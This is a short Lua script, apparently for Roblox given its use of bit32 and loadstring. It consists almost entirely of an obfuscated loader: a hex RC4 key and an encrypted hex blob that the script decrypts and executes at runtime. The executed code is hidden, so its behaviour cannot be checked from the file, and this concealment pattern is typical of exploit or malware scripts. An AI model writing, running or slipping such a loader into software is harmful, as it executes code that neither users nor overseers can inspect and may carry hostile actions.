--[[ ⚓ El Capitan on top ]]
local k="c6e1bd04cb67cfc0b7658e9d13f57de0a8bf60e4f4d5253818bcdd05272d3ee0"
local d="021a0a79cc8e0336d51a0179f2da063368838f47290e93ae3b779d3b2f96f9c4fba0200586c6a1ca2f4093b9ed5c0f09312124d098ae4b5fabc15c08e2b21afc763580a78d393e29784f89b45c674c0972a22abb9f8be63be2f64a3caec35b49dba581ce23325c5d7b97ea2c892b725e717510e52039f66fdcbe990e622de8d00a83da08b272f5b115f53f757ac7cf6b16058d5722d95f2e3dd13bee0da3fc453271e0bad06f84415cfd0fa72e6777c9869c07ce47808a9c550a50e68570fc584873ec6676b7a54911021b92d2cf5e88f5fd0b236d0fe196d0269eedb41ff79b64a5b64f8761d6ad6d748385e2f78906b637505f4101af738a909f0e11144cdeb61b643a4ba32ecba60f004959f12a09acf7cbc68f94379ee70ccb010a7f22c38a38b2f3a7a87ea23a194e776d6ced8af665c4277a63a6839af09e2a018be3fb93129a07374e5093f579a36c67a5ead9a28b7faabbd7d006f0e80363ec655ae90a56877f978851960b1feb8ee3b3616db47bd08d6615a3ffbe76e161f916bc875e9624e72f97cb2e495e05650accda4d08ae169c1cd2"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
